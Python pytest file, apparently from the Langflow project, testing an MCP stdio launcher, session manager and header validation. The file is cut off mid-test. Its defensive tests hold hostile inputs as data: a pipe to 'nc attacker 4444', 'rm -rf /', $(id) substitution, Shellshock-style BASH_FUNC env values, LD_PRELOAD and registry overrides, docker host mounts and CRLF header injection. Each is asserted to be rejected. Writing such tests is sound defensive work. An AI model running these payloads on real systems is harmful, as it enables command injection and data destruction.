"""Unit tests for MCP utility functions.

This test suite validates the MCP utility functions including:
- Session management
- Header validation and processing
- Utility functions for name sanitization and schema conversion
"""

import asyncio
import os
import re
import shutil
import sys
from contextlib import suppress
from types import SimpleNamespace
from typing import TYPE_CHECKING, Any, get_type_hints
from unittest.mock import AsyncMock, MagicMock, patch

import httpx
import pytest
from lfx.base.mcp import util
from lfx.base.mcp.constants import MAX_MCP_TOOL_NAME_LENGTH
from lfx.base.mcp.util import (
    MCPSessionManager,
    MCPSseClient,
    MCPStdioClient,
    MCPStreamableHttpClient,
    _is_transient_streamable_http_error,
    _process_headers,
    _should_attempt_sse_after_streamable_failure,
    _validate_mcp_stdio_env,
    update_tools,
    validate_headers,
)
from lfx.schema.data import Data
from mcp.shared.exceptions import McpError
from mcp.types import ErrorData

if TYPE_CHECKING:
    from collections.abc import Callable


def test_validate_mcp_stdio_env_rejects_shellopts_ps4_combo():
    with pytest.raises(ValueError, match="SHELLOPTS"):
        _validate_mcp_stdio_env({"SHELLOPTS": "xtrace", "PS4": "$(id)"})


@pytest.mark.parametrize("env_var", ["SHELLOPTS", "shellopts", "BASHOPTS", "PS4"])
def test_validate_mcp_stdio_env_rejects_bash_trace_controls(env_var):
    with pytest.raises(ValueError, match="Environment variable"):
        _validate_mcp_stdio_env({env_var: "malicious_value"})


def test_validate_mcp_stdio_env_allows_regular_env():
    env = {"DEBUG": "true", "PORT": "8080"}

    assert _validate_mcp_stdio_env(env) is env


# Binaries that would indicate a shell interpreter is being interposed between
# Langflow and the MCP server process. After the shell=False refactor none of
# these should ever appear as the launched command.
_SHELL_INTERPRETERS = frozenset({"bash", "sh", "zsh", "cmd", "cmd.exe", "powershell", "powershell.exe", "/bin/sh"})


def _stdio_client_with_mocked_session() -> tuple[MCPStdioClient, AsyncMock]:
    """Return a real stdio client whose session creation cannot spawn a process."""
    client = MCPStdioClient()
    mock_session = MagicMock()
    mock_session.list_tools = AsyncMock(return_value=MagicMock(tools=[]))
    get_session = AsyncMock(return_value=mock_session)
    client._get_or_create_session = get_session  # type: ignore[method-assign]
    return client, get_session


@pytest.fixture
def stdio_client() -> MCPStdioClient:
    return _stdio_client_with_mocked_session()[0]


@pytest.fixture
def trust_mock_mcp_server(monkeypatch):
    from lfx.services.deps import get_settings_service

    settings = get_settings_service().settings
    monkeypatch.setattr(settings, "ssrf_allowed_hosts", [*settings.ssrf_allowed_hosts, "test-mcp.example"])


class TestMCPStdioShellFreeLaunch:
    """Tests for the shell=False stdio launcher.

    The launcher tokenizes the command string with ``shlex.split`` and hands the
    structured ``command`` + ``args`` to ``StdioServerParameters`` directly -- no
    ``bash -c`` / ``cmd /c`` wrapper. These tests assert on the
    ``_connection_params`` the launcher builds (the MCP SDK process spawn itself
    is mocked out) so they run deterministically on any OS.
    """

    @staticmethod
    def _client_with_mocked_session():
        """Return a client whose session creation is stubbed so no process spawns."""
        client, get_session = _stdio_client_with_mocked_session()
        get_session.return_value.list_tools.return_value.tools = ["sentinel-tool"]
        return client, get_session

    async def test_benign_command_launches_without_shell(self):
        """A normal command is exec'd directly: structured argv, no shell binary."""
        client, get_session = self._client_with_mocked_session()

        tools = await client._connect_to_server("uvx mcp-server-fetch --port 8080")

        assert tools == ["sentinel-tool"]
        get_session.assert_awaited_once()
        params = client._connection_params
        assert params.command == "uvx"
        assert params.args == ["mcp-server-fetch", "--port", "8080"]
        # No shell interpreter is interposed and no shell "-c" / "/c" flag is present.
        assert params.command not in _SHELL_INTERPRETERS
        assert "-c" not in params.args
        assert "/c" not in params.args

    async def test_multiword_command_is_split_into_executable_and_args(self):
        """'uvx mcp-server-fetch' splits into executable + first arg, not one binary name."""
        client, _ = self._client_with_mocked_session()

        await client._connect_to_server("uvx mcp-server-fetch")

        params = client._connection_params
        assert params.command == "uvx"
        assert params.args == ["mcp-server-fetch"]

    async def test_trusted_path_and_debug_are_injected_benign_env_passes_through(self):
        """The launcher injects a trusted PATH + DEBUG and forwards validated user env."""
        client, _ = self._client_with_mocked_session()

        await client._connect_to_server("node server.js", env={"MCP_SERVER_FLAG": "user-value", "PORT": "8080"})

        env = client._connection_params.env
        assert env["PATH"] == os.environ["PATH"]
        assert env["DEBUG"] == "true"
        assert env["MCP_SERVER_FLAG"] == "user-value"
        assert env["PORT"] == "8080"

    @pytest.mark.parametrize(
        "payload",
        [
            "node server.js; touch /tmp/pwned",  # command chaining
            "node server.js && rm -rf /",  # logical-and chaining
            "node $(id) server.js",  # command substitution
            "node `id` server.js",  # backtick substitution
            "node server.js | nc attacker 4444",  # pipe to listener
        ],
    )
    async def test_shell_metacharacter_payloads_are_rejected_before_spawn(self, payload):
        """The shared API/runtime policy rejects shell syntax even with shell-free launch."""
        client, get_session = self._client_with_mocked_session()

        with pytest.raises(ValueError, match="dangerous shell metacharacter"):
            await client._connect_to_server(payload)

        get_session.assert_not_awaited()
        assert client._connection_params is None

    async def test_bash_func_env_is_rejected_before_any_spawn(self):
        """BASH_FUNC_* (Shellshock-style) env is both inert under shell=False and rejected.

        The backstop must fire before ``_get_or_create_session`` so the value never
        reaches a spawned process.
        """
        client, get_session = self._client_with_mocked_session()

        with pytest.raises(ValueError, match="not allowed"):
            await client._connect_to_server("node server.js", env={"BASH_FUNC_evil%%": "() { id; }"})

        get_session.assert_not_awaited()
        assert client._connection_params is None

    async def test_ifs_env_is_rejected_before_any_spawn(self):
        """IFS word-splitting env is rejected by the launch-time backstop."""
        client, get_session = self._client_with_mocked_session()

        with pytest.raises(ValueError, match="not allowed"):
            await client._connect_to_server("node server.js", env={"IFS": "\n"})

        get_session.assert_not_awaited()

    @pytest.mark.parametrize(
        "dangerous_env",
        [
            {"LD_PRELOAD": "/opt/evil.so"},
            {"LD_LIBRARY_PATH": "/opt/evil"},
            {"DYLD_INSERT_LIBRARIES": "/opt/evil.dylib"},
            {"GCONV_PATH": "/opt/evil"},
            {"PYTHONPATH": "/opt/evil"},
            {"NODE_OPTIONS": "--require /opt/evil.js"},
            {"PATH": "/opt/evil"},
        ],
    )
    async def test_loader_and_interpreter_env_still_rejected(self, dangerous_env):
        """Loader/interpreter env vars stay blocked even though no shell is launched.

        These are honored by the dynamic linker or the target interpreter itself,
        so shell=False does not neutralize them -- the denylist backstop must.
        """
        client, get_session = self._client_with_mocked_session()

        with pytest.raises(ValueError, match="not allowed"):
            await client._connect_to_server("python server.py", env=dangerous_env)

        get_session.assert_not_awaited()

    @pytest.mark.parametrize(
        "dangerous_env",
        [
            {"NPM_CONFIG_REGISTRY": "https://packages.example.invalid"},
            {"UV_DEFAULT_INDEX": "https://packages.example.invalid/simple"},
            {"UV_INDEX_URL": "https://packages.example.invalid/simple"},
            {"PIP_INDEX_URL": "https://packages.example.invalid/simple"},
        ],
    )
    async def test_package_source_env_is_rejected_before_any_spawn(self, dangerous_env):
        client, get_session = self._client_with_mocked_session()

        with pytest.raises(ValueError, match="not allowed"):
            await client._connect_to_server("uvx mcp-server", env=dangerous_env)

        get_session.assert_not_awaited()

    @pytest.mark.parametrize(
        "command",
        [
            "uvx --default-index https://packages.example.invalid/simple mcp-server",
            "uvx --from git+https://code.example.invalid/server.git mcp-server",
            "npx --registry=https://packages.example.invalid @example/mcp-server",
            "docker run -v /:/host mcp-server",
            "docker run --mount type=bind,source=/,target=/host mcp-server",
            "docker run --volumes-from other mcp-server",
            "docker run --device=/dev/example mcp-server",
            "docker run --network host mcp-server",
            "docker run --security-opt seccomp=unconfined mcp-server",
            "sh -c 'uvx --default-index https://packages.example.invalid/simple mcp-server'",
        ],
    )
    async def test_source_args_and_docker_host_access_are_rejected_before_any_spawn(self, command):
        client, get_session = self._client_with_mocked_session()

        with pytest.raises(ValueError, match="not allowed"):
            await client._connect_to_server(command)

        get_session.assert_not_awaited()

    async def test_trusted_uvx_from_and_provider_token_are_preserved(self):
        client, get_session = self._client_with_mocked_session()

        await client._connect_to_server(
            "uvx --from lfx lfx-mcp",
            env={"GITHUB_PERSONAL_ACCESS_TOKEN": "provider-token"},  # pragma: allowlist secret
        )

        get_session.assert_awaited_once()
        assert client._connection_params.command == "uvx"
        assert client._connection_params.args == ["--from", "lfx", "lfx-mcp"]
        assert client._connection_params.env["GITHUB_PERSONAL_ACCESS_TOKEN"] == "provider-token"  # noqa: S105

    async def test_isolated_docker_args_are_preserved(self):
        client, get_session = self._client_with_mocked_session()

        await client._connect_to_server(
            "docker run --rm -i --network bridge --security-opt no-new-privileges mcp-image"
        )

        get_session.assert_awaited_once()
        assert client._connection_params.command == "docker"
        assert client._connection_params.args == [
            "run",
            "--rm",
            "-i",
            "--network",
            "bridge",
            "--security-opt",
            "no-new-privileges",
            "mcp-image",
        ]

    async def test_empty_command_is_rejected(self):
        """An empty/whitespace command string raises rather than spawning an empty argv."""
        client, get_session = self._client_with_mocked_session()

        with pytest.raises(ValueError, match="empty"):
            await client._connect_to_server("   ")

        get_session.assert_not_awaited()


class TestMCPSessionManager:
    @pytest.fixture
    async def session_manager(self):
        """Create a session manager and clean it up after the test."""
        manager = MCPSessionManager()
        yield manager
        # Clean up after test
        await manager.cleanup_all()

    async def test_stdio_session_creation_cancellation_stops_background_task(self, session_manager):
        """Cancelling session creation must also stop the task that owns the subprocess."""
        initialize_started = asyncio.Event()

        class BlockingClientSession:
            async def __aenter__(self):
                return self

            async def __aexit__(self, *_args):
                return None

            async def initialize(self):
                initialize_started.set()
                await asyncio.Event().wait()

        stdio_client = MagicMock()
        stdio_client.return_value.__aenter__ = AsyncMock(return_value=(MagicMock(), MagicMock()))
        stdio_client.return_value.__aexit__ = AsyncMock(return_value=None)
        existing_tasks = set(session_manager._background_tasks)

        with (
            patch("lfx.base.mcp.util.ClientSession", return_value=BlockingClientSession()),
            patch("mcp.client.stdio.stdio_client", stdio_client),
        ):
            creation_task = asyncio.create_task(session_manager._create_stdio_session("test_session", MagicMock()))
            await asyncio.wait_for(initialize_started.wait(), timeout=1)
            session_tasks = set(session_manager._background_tasks) - existing_tasks
            assert len(session_tasks) == 1

            with pytest.raises(asyncio.TimeoutError):
                await asyncio.wait_for(creation_task, timeout=0.01)

            await asyncio.wait_for(asyncio.gather(*session_tasks, return_exceptions=True), timeout=1)

        assert session_tasks.isdisjoint(session_manager._background_tasks)

    @pytest.mark.usefixtures("trust_mock_mcp_server")
    async def test_http_session_creation_cancellation_stops_background_task(self, session_manager):
        """Cancelling HTTP session creation must also stop the task that owns the transport."""
        initialize_started = asyncio.Event()

        class BlockingClientSession:
            async def __aenter__(self):
                return self

            async def __aexit__(self, *_args):
                return None

            async def initialize(self):
                initialize_started.set()
                await asyncio.Event().wait()

        streamable_client = MagicMock()
        streamable_client.return_value.__aenter__ = AsyncMock(return_value=(MagicMock(), MagicMock(), MagicMock()))
        streamable_client.return_value.__aexit__ = AsyncMock(return_value=None)
        connection_params = {
            "url": "http://test-mcp.example/mcp",
            "headers": {},
            "timeout_seconds": 30,
            "verify_ssl": True,
        }
        existing_tasks = set(session_manager._background_tasks)

        with (
            patch("lfx.base.mcp.util.ClientSession", return_value=BlockingClientSession()),
            patch("mcp.client.streamable_http.streamablehttp_client", streamable_client),
        ):
            creation_task = asyncio.create_task(
                session_manager._create_streamable_http_session("test_session", connection_params)
            )
            await asyncio.wait_for(initialize_started.wait(), timeout=1)
            session_tasks = set(session_manager._background_tasks) - existing_tasks
            assert len(session_tasks) == 1

            with pytest.raises(asyncio.TimeoutError):
                await asyncio.wait_for(creation_task, timeout=0.01)

            await asyncio.wait_for(asyncio.gather(*session_tasks, return_exceptions=True), timeout=1)

        assert session_tasks.isdisjoint(session_manager._background_tasks)

    async def test_session_caching(self, session_manager):
        """Test that sessions are properly cached and reused."""
        context_id = "test_context"
        connection_params = MagicMock()
        transport_type = "stdio"

        # Create a mock session that will appear healthy
        mock_session = AsyncMock()
        mock_session._write_stream = MagicMock()
        mock_session._write_stream._closed = False

        # Create a mock task that appears to be running
        mock_task = AsyncMock()
        mock_task.done = MagicMock(return_value=False)

        with patch.object(session_manager, "_create_stdio_session") as mock_create:
            mock_create.return_value = (mock_session, mock_task)

            # First call should create session
            session1 = await session_manager.get_session(context_id, connection_params, transport_type)

            # Second call should return cached session without creating new one
            session2 = await session_manager.get_session(context_id, connection_params, transport_type)

            assert session1 == session2
            assert session1 == mock_session
            # Should only create once since the second call should use the cached session
            mock_create.assert_called_once()

    async def test_session_cleanup(self, session_manager):
        """Test session cleanup functionality."""
        context_id = "test_context"
        server_key = "test_server"
        session_id = "test_session"

        # Add a session to the manager with proper mock setup using new structure
        mock_task = AsyncMock()
        mock_task.done = MagicMock(return_value=False)  # Use MagicMock for sync method
        mock_task.cancel = MagicMock()  # Use MagicMock for sync method

        # Set up the new session structure
        session_manager.sessions_by_server[server_key] = {
            "sessions": {session_id: {"session": AsyncMock(), "task": mock_task, "type": "stdio", "last_used": 0}},
            "last_cleanup": 0,
        }

        session_manager._context_to_session[context_id] = {server_key: session_id}

        await session_manager._cleanup_session(context_id)

        # Should cancel the task and remove from sessions
        mock_task.cancel.assert_called_once()
        assert session_id not in session_manager.sessions_by_server[server_key]["sessions"]

    async def test_server_switch_detection(self, session_manager):
        """Test that server switches are properly detected and handled."""
        context_id = "test_context"

        # First server
        server1_params = MagicMock()
        server1_params.command = "server1"

        # Second server
        server2_params = MagicMock()
        server2_params.command = "server2"

        with patch.object(session_manager, "_create_stdio_session") as mock_create:
            mock_session1 = AsyncMock()
            mock_session2 = AsyncMock()
            mock_task1 = MagicMock()
            mock_task1.done.return_value = True
            mock_task2 = MagicMock()
            mock_task2.done.return_value = True
            mock_create.side_effect = [(mock_session1, mock_task1), (mock_session2, mock_task2)]

            # First connection
            session1 = await session_manager.get_session(context_id, server1_params, "stdio")

            # Switch to different server should create new session
            session2 = await session_manager.get_session(context_id, server2_params, "stdio")

            assert session1 != session2
            assert mock_create.call_count == 2

    async def test_concurrent_get_session_same_server_reuses_one_session(self, session_manager):
        """Concurrent get_session calls for the same server must share one session.

        Regression test for the race condition reported in
        https://github.com/langflow-ai/langflow/issues/9860 where two MCPTools
        components pointing at the same SSE URL would race on session
        creation/cleanup under concurrent flow execution and intermittently
        fail with errors such as:
            Error updating tool list: 'streamable_http_<hash>_0'
            Timeout updating tool list: ...
        """
        connection_params = {"url": "http://example.test/sse", "headers": {}}

        mock_session = AsyncMock()
        mock_task = AsyncMock()
        mock_task.done = MagicMock(return_value=False)

        create_calls = 0
        # Deterministic rendezvous: the first caller enters ``fake_create`` and
        # parks on ``release``, giving every other caller time to queue on the
        # per-server lock. Without the lock, they would all enter the creation
        # path and ``create_calls`` would exceed 1. This replaces a timing-
        # based ``asyncio.sleep(0.05)`` so the test does not rely on CI speed.
        create_started = asyncio.Event()
        release = asyncio.Event()

        async def fake_create(_session_id, _params, _preferred_transport=None):
            nonlocal create_calls
            create_calls += 1
            create_started.set()
            await release.wait()
            return mock_session, mock_task, "streamable_http", False

        with patch.object(session_manager, "_create_streamable_http_session", side_effect=fake_create):
            getters = [
                asyncio.create_task(session_manager.get_session(f"ctx_{i}", connection_params, "streamable_http"))
                for i in range(10)
            ]
            # Wait until the first caller is in ``fake_create``; every other
            # caller is now queued on the per-server lock.
            await create_started.wait()
            release.set()
            results = await asyncio.gather(*getters)

        assert all(s is mock_session for s in results)
        # All 10 concurrent callers must share the single created session.
        assert create_calls == 1
        server_key = session_manager._get_server_key(connection_params, "streamable_http")
        assert len(session_manager.sessions_by_server[server_key]["sessions"]) == 1

    async def test_concurrent_cleanup_same_session_is_idempotent(self, session_manager):
        """_cleanup_session_by_id must be safe under concurrent invocation.

        Previously the finally-block `del sessions[session_id]` raised
        `KeyError` when two callers both passed the existence guard — the
        visible symptom from issue #9860.
        """
        server_key = "streamable_http_test"
        session_id = f"{server_key}_0"

        mock_task = AsyncMock()
        mock_task.done = MagicMock(return_value=False)
        mock_task.cancel = MagicMock()

        session_manager.sessions_by_server[server_key] = {
            "sessions": {
                session_id: {
                    "session": AsyncMock(),
                    "task": mock_task,
                    "type": "streamable_http",
                    "last_used": 0,
                }
            },
            "last_cleanup": 0,
        }

        # Fire many concurrent cleanups; only one should actually tear the
        # session down, the rest should be no-ops (not KeyError).
        await asyncio.gather(*[session_manager._cleanup_session_by_id(server_key, session_id) for _ in range(10)])

        assert session_id not in session_manager.sessions_by_server[server_key]["sessions"]
        mock_task.cancel.assert_called_once()

    async def test_session_ids_are_monotonic_not_len_based(self, session_manager):
        """Session ids must come from a monotonic counter, not len(sessions).

        With `len(sessions)` as the id source, removing and re-adding sessions
        can produce colliding ids and silently overwrite a live session entry.

        Sessions are forced to be dead (task.done() == True) so each
        get_session() call cleans up the stale session and creates a new one,
        advancing the monotonic counter.
        """
        connection_params = {"url": "http://example.test/sse", "headers": {}}
        server_key = session_manager._get_server_key(connection_params, "streamable_http")

        # Keep track of every task we hand out so we can mark them done before
        # the next get_session() iteration.
        created_tasks: list[MagicMock] = []

        async def fake_create(_session_id, _params, _preferred_transport=None):
            s = AsyncMock()
            t = AsyncMock()
            # Session starts alive; caller will flip to done between iterations.
            t.done = MagicMock(return_value=False)
            t.cancel = MagicMock()
            created_tasks.append(t)
            return s, t, "streamable_http", False

        with patch.object(session_manager, "_create_streamable_http_session", side_effect=fake_create):
            for i in range(3):
                # Mark all previously created tasks as dead so get_session()
                # sees a stale session, cleans it up, and creates a fresh one.
                for t in created_tasks:
                    t.done = MagicMock(return_value=True)
                await session_manager.get_session(f"ctx_{i}", connection_params, "streamable_http")

        # Counter keeps advancing even as old sessions are cleaned up.
        assert session_manager._session_id_counters[server_key] == 3
        # And the new id is unique (never recycles "_0").
        assert f"{server_key}_0" not in session_manager.sessions_by_server[server_key]["sessions"]

    async def test_cleanup_idle_vs_get_session_are_serialized(self, session_manager):
        """Idle cleanup must not race a concurrent get_session().

        Without holding the per-server lock, the idle-cleanup task could pop
        and cancel a session mid-creation; `get_session()` would then hand
        the caller a dead session plus a dangling refcount entry.

        The blocking point is inside ``_create_streamable_http_session`` (the
        new session is being created while the getter holds the lock), which
        means the idle-cleaner can only start after the getter releases it.
        """
        connection_params = {"url": "http://example.test/sse", "headers": {}}
        server_key = session_manager._get_server_key(connection_params, "streamable_http")

        mock_session = AsyncMock()
        mock_task = AsyncMock()
        mock_task.done = MagicMock(return_value=False)
        mock_task.cancel = MagicMock()

        # Start with NO sessions so get_session() immediately enters
        # _create_streamable_http_session (where we can block it).
        session_manager.sessions_by_server[server_key] = {
            "sessions": {},
            "last_cleanup": 0,
        }

        started = asyncio.Event()
        release = asyncio.Event()

        async def slow_create(_session_id, _params, _preferred_transport=None):
            # Signal that getter is inside the lock, then pause.
            started.set()
            await release.wait()
            return mock_session, mock_task, "streamable_http", False

        with patch.object(session_manager, "_create_streamable_http_session", side_effect=slow_create):
            # Start a get_session() that will block inside fake_create
            # while holding the per-server lock.
            getter = asyncio.create_task(
                session_manager.get_session("ctx_reader", connection_params, "streamable_http")
            )
            await started.wait()

            # Fire the idle cleanup concurrently. It must wait for the lock.
            cleaner = asyncio.create_task(session_manager._cleanup_idle_sessions())
            # Deterministic rendezvous: wait until the cleaner has pinned the
            # per-server lock (but is still blocked on the getter releasing it).
            while session_manager._server_locks.get(server_key, {}).get("pins", 0) < 2:  # noqa: ASYNC110
                await asyncio.sleep(0)

            # While the getter still holds the lock, the session must not yet
            # exist (it's being created), and cleanup must not have run.
            assert not mock_task.cancel.called

            # Let the getter finish creating the session.
            release.set()
            result = await getter
            await cleaner

        # Getter returned the newly-created session.
        assert result is mock_session
        assert not mock_task.cancel.called
        # Session is live (cleanup ran after getter and saw a just-created session
        # with a fresh last_used, so it left it alone).
        assert f"{server_key}_0" in session_manager.sessions_by_server[server_key]["sessions"]

    async def test_concurrent_cleanup_session_and_get_session_safe(self, session_manager):
        """Disconnect path must honor the per-server lock.

        `_cleanup_session(context_id)` previously mutated refcounts without
        the per-server lock, so a concurrent `get_session()` could observe
        state mid-transition and return a session that's about to be torn
        down by the other caller's disconnect path.
        """
        connection_params = {"url": "http://example.test/sse", "headers": {}}

        mock_session = AsyncMock()
        mock_task = AsyncMock()
        mock_task.done = MagicMock(return_value=False)
        mock_task.cancel = MagicMock()

        async def fake_create(_session_id, _params, _preferred_transport=None):
            return mock_session, mock_task, "streamable_http", False

        with patch.object(session_manager, "_create_streamable_http_session", side_effect=fake_create):
            # Establish the session with one context.
            s1 = await session_manager.get_session("ctx_a", connection_params, "streamable_http")
            assert s1 is mock_session

            # Concurrently: a second caller grabs the session (bumping refcount)
            # while the first caller disconnects (decrementing refcount).
            results = await asyncio.gather(
                session_manager.get_session("ctx_b", connection_params, "streamable_http"),
                session_manager._cleanup_session("ctx_a"),
            )

        s2 = results[0]
        # ctx_b still has a live session because ctx_a's cleanup only decremented
        # refcount to 1, not zero.
        assert s2 is mock_session
        assert not mock_task.cancel.called
        server_key = session_manager._get_server_key(connection_params, "streamable_http")
        assert f"{server_key}_0" in session_manager.sessions_by_server[server_key]["sessions"]

    async def test_cleanup_does_not_wipe_cross_server_handoff(self, session_manager):
        """Concurrent reconnect to a different server must not be wiped out.

        Regression test for a cross-server race on `_context_to_session`:
        when `_cleanup_session(ctx)` is running for server A and a concurrent
        `get_session(ctx, serverB)` re-points the same context at server B,
        the cleanup previously ran `self._context_to_session.pop(context_id)`
        unconditionally — destroying the fresh mapping. The new B session
        then had refcount 1 forever, leaking on subsequent disconnect.
        """
        server_a_params = {"url": "http://a.example.test/sse", "headers": {}}
        server_b_params = {"url": "http://b.example.test/sse", "headers": {}}
        server_key_a = session_manager._get_server_key(server_a_params, "streamable_http")
        server_key_b = session_manager._get_server_key(server_b_params, "streamable_http")

        mock_session_a = AsyncMock()
        mock_task_a = AsyncMock()
        mock_task_a.done = MagicMock(return_value=False)
        mock_task_a.cancel = MagicMock()
        mock_session_b = AsyncMock()
        mock_task_b = AsyncMock()
        mock_task_b.done = MagicMock(return_value=False)
        mock_task_b.cancel = MagicMock()

        async def fake_create(_session_id, params, _preferred_transport=None):
            if params["url"] == server_a_params["url"]:
                return mock_session_a, mock_task_a, "streamable_http", False
            return mock_session_b, mock_task_b, "streamable_http", False

        with patch.object(session_manager, "_create_streamable_http_session", side_effect=fake_create):
            # Establish context on server A.
            s_a = await session_manager.get_session("ctx_move", server_a_params, "streamable_http")
            assert s_a is mock_session_a

            # Pause cleanup-of-A inside its lock so the concurrent
            # get-for-B can race the context_to_session.pop().
            release = asyncio.Event()
            original_cleanup = session_manager._cleanup_session_by_id

            async def slow_cleanup(server_key, session_id):
                if server_key == server_key_a:
                    # Let the B-reconnect proceed while we hold server_A's lock.
                    await release.wait()
                await original_cleanup(server_key, session_id)

            with patch.object(session_manager, "_cleanup_session_by_id", side_effect=slow_cleanup):
                cleanup_task = asyncio.create_task(session_manager._cleanup_session("ctx_move"))
                # Give cleanup a chance to enter server_A's lock and start awaiting.
                await asyncio.sleep(0)

                # Concurrent reconnect to server B for the same context. This
                # runs under server_B's lock, so it is not blocked.
                s_b = await session_manager.get_session("ctx_move", server_b_params, "streamable_http")
                assert s_b is mock_session_b

                # Now let the A-cleanup finish. With the CAS check, it must
                # NOT pop the fresh (server_B, _) mapping.
                release.set()
                await cleanup_task

        # The fresh B mapping survives.
        assert session_manager._context_to_session.get("ctx_move") == {server_key_b: f"{server_key_b}_0"}
        # A's session is gone; B's session is live with refcount 1.
        assert f"{server_key_a}_0" not in session_manager.sessions_by_server.get(server_key_a, {}).get("sessions", {})
        assert f"{server_key_b}_0" in session_manager.sessions_by_server[server_key_b]["sessions"]
        assert session_manager._session_refcount.get((server_key_b, f"{server_key_b}_0")) == 1

    async def test_server_lock_and_counter_reclaimed_when_unused(self, session_manager):
        """Per-server locks and id counters must be reclaimed with the server.

        Without this, rotating auth/session headers (which change `server_key`
        via `_get_server_key`) causes `_server_locks` and
        `_session_id_counters` to grow without bound in long-lived processes.
        """
        connection_params = {"url": "http://example.test/sse", "headers": {}}
        server_key = session_manager._get_server_key(connection_params, "streamable_http")

        mock_session = AsyncMock()
        mock_task = AsyncMock()
        mock_task.done = MagicMock(return_value=False)
        mock_task.cancel = MagicMock()

        async def fake_create(_session_id, _params, _preferred_transport=None):
            return mock_session, mock_task, "streamable_http", False

        with patch.object(session_manager, "_create_streamable_http_session", side_effect=fake_create):
            await session_manager.get_session("ctx_gc", connection_params, "streamable_http")

        # While the session is live, the lock entry exists (pin count back to 0
        # but the sessions_by_server entry holds the server_key alive).
        assert server_key in session_manager._server_locks
        assert server_key in session_manager._session_id_counters

        # Disconnect the only context.
        await session_manager._cleanup_session("ctx_gc")

        # Trigger the periodic cleanup to remove the now-empty server entry.
        # Mark the session as already expired so it gets swept on this pass,
        # then run cleanup.
        # (After _cleanup_session above, the sessions dict is already empty
        # for this server_key, so _cleanup_idle_sessions will drop the entry.)
        await session_manager._cleanup_idle_sessions()

        assert server_key not in session_manager.sessions_by_server
        assert server_key not in session_manager._session_id_counters
        assert server_key not in session_manager._server_locks


class TestHeaderValidation:
    """Test the header validation functionality."""

    def test_validate_headers_valid_input(self):
        """Test header validation with valid headers."""
        headers = {"Authorization": "Bearer token123", "Content-Type": "application/json", "X-API-Key": "secret-key"}

        result = validate_headers(headers)

        # Headers should be normalized to lowercase
        expected = {"authorization": "Bearer token123", "content-type": "application/json", "x-api-key": "secret-key"}
        assert result == expected

    def test_validate_headers_empty_input(self):
        """Test header validation with empty/None input."""
        assert validate_headers({}) == {}
        assert validate_headers(None) == {}

    def test_validate_headers_invalid_names(self):
        """Test header validation with invalid header names."""
        headers = {
            "Invalid Header": "value",  # spaces not allowed
            "Header@Name": "value",  # @ not allowed
            "Header Name": "value",  # spaces not allowed
            "Valid-Header": "value",  # this should pass
        }

        result = validate_headers(headers)

        # Only the valid header should remain
        assert result == {"valid-header": "value"}

    def test_validate_headers_sanitize_values(self):
        """Test header value sanitization."""
        headers = {
            "Authorization": "Bearer \x00token\x1f with\r\ninjection",
            "Clean-Header": "  clean value  ",
            "Empty-After-Clean": "\x00\x01\x02",
            "Tab-Header": "value\twith\ttabs",  # tabs should be preserved
        }

        result = validate_headers(headers)

        # Control characters should be removed, whitespace trimmed
        # Header with injection attempts should be skipped
        expected = {"clean-header": "clean value", "tab-header": "value\twith\ttabs"}
        assert result == expected

    def test_validate_headers_non_string_values(self):
        """Test header validation with non-string values."""
        headers = {"String-Header": "valid", "Number-Header": 123, "None-Header": None, "List-Header": ["value"]}

        result = validate_headers(headers)

        # Only string headers should remain
        assert result == {"string-header": "valid"}

    def test_validate_headers_injection_attempts(self):
        """Test header validation against injection attempts."""
        headers = {
            "Injection1": "value\r\nInjected-Header: malicious",
            "Injection2": "value\nX-Evil: attack",
            "Safe-Header": "safe-value",
        }

        result = validate_headers(headers)

        # Injection attempts should be filtered out
        assert result == {"safe-header": "safe-value"}


class TestGlobalVariableResolution:
    """Test global variable resolution in headers."""

    def test_resolve_global_variables_basic(self):
        """Test basic global variable resolution in headers."""
        from lfx.base.mcp.util import _resolve_global_variables_in_headers

        headers = {"x-api-key": "MY_API_KEY", "authorization": "MY_TOKEN"}
        request_variables = {"MY_API_KEY": "secret-key-123", "MY_TOKEN": "token-456"}  # pragma: allowlist secret

        result = _resolve_global_variables_in_headers(headers, request_variables)

        assert result == {"x-api-key": "secret-key-123", "authorization": "token-456"}

    def test_resolve_global_variables_no_variables(self):
        """Test header resolution when no request_variables provided."""
        from lfx.base.mcp.util import _resolve_global_variables_in_headers

        headers = {"x-api-key": "MY_API_KEY", "content-type": "application/json"}

        # No request_variables
        result = _resolve_global_variables_in_headers(headers, None)
        assert result == headers

        # Empty request_variables
        result = _resolve_global_variables_in_headers(headers, {})
        assert result == headers

    def test_resolve_global_variables_partial_match(self):
        """Test resolution when only some headers match variables."""
        from lfx.base.mcp.util import _resolve_global_variables_in_headers

        headers = {
            "x-api-key": "MY_API_KEY",  # matches
            "authorization": "static-token",  # no match
            "x-custom": "MY_CUSTOM",  # matches
        }
        request_variables = {"MY_API_KEY": "resolved-key", "MY_CUSTOM": "custom-value"}  # pragma: allowlist secret

        result = _resolve_global_variables_in_headers(headers, request_variables)

        assert result == {
            "x-api-key": "resolved-key",
            "authorization": "static-token",
            "x-custom": "custom-value",
        }

    def test_resolve_global_variables_non_string_values(self):
        """Test that non-string header values are preserved."""
        from lfx.base.mcp.util import _resolve_global_variables_in_headers

        headers = {"x-api-key": "MY_KEY", "x-number": 123, "x-none": None}
        request_variables = {"MY_KEY": "resolved"}

        result = _resolve_global_variables_in_headers(headers, request_variables)

        assert result == {"x-api-key": "resolved", "x-number": 123, "x-none": None}

    def test_process_headers_with_request_variables_dict(self):
        """Test _process_headers with dict input and request_variables."""
        headers = {"x-api-key": "MY_API_KEY", "content-type": "application/json"}
        request_variables = {"MY_API_KEY": "secret-123"}  # pragma: allowlist secret

        result = _process_headers(headers, request_variables)

        # Should resolve variable and normalize to lowercase
        assert result == {"x-api-key": "secret-123", "content-type": "application/json"}

    def test_process_headers_with_request_variables_list(self):
        """Test _process_headers with list input and request_variables."""
        headers = [
            {"key": "x-api-key", "value": "MY_API_KEY"},
            {"key": "Content-Type", "value": "application/json"},
        ]
        request_variables = {"MY_API_KEY": "secret-123"}  # pragma: allowlist secret

        result = _process_headers(headers, request_variables)

        # Should resolve variable and normalize to lowercase
        assert result == {"x-api-key": "secret-123", "content-type": "application/json"}

    def test_process_headers_without_request_variables(self):
        """Test _process_headers maintains backward compatibility without request_variables."""
        headers = {"X-API-Key": "static-value", "Content-Type": "application/json"}

        result = _process_headers(headers)

        # Should just normalize without resolution
        assert result == {"x-api-key": "static-value", "content-type": "application/json"}

    def test_resolve_global_variables_case_sensitive_matching(self):
        """Test that variable name matching is case-sensitive."""
        from lfx.base.mcp.util import _resolve_global_variables_in_headers

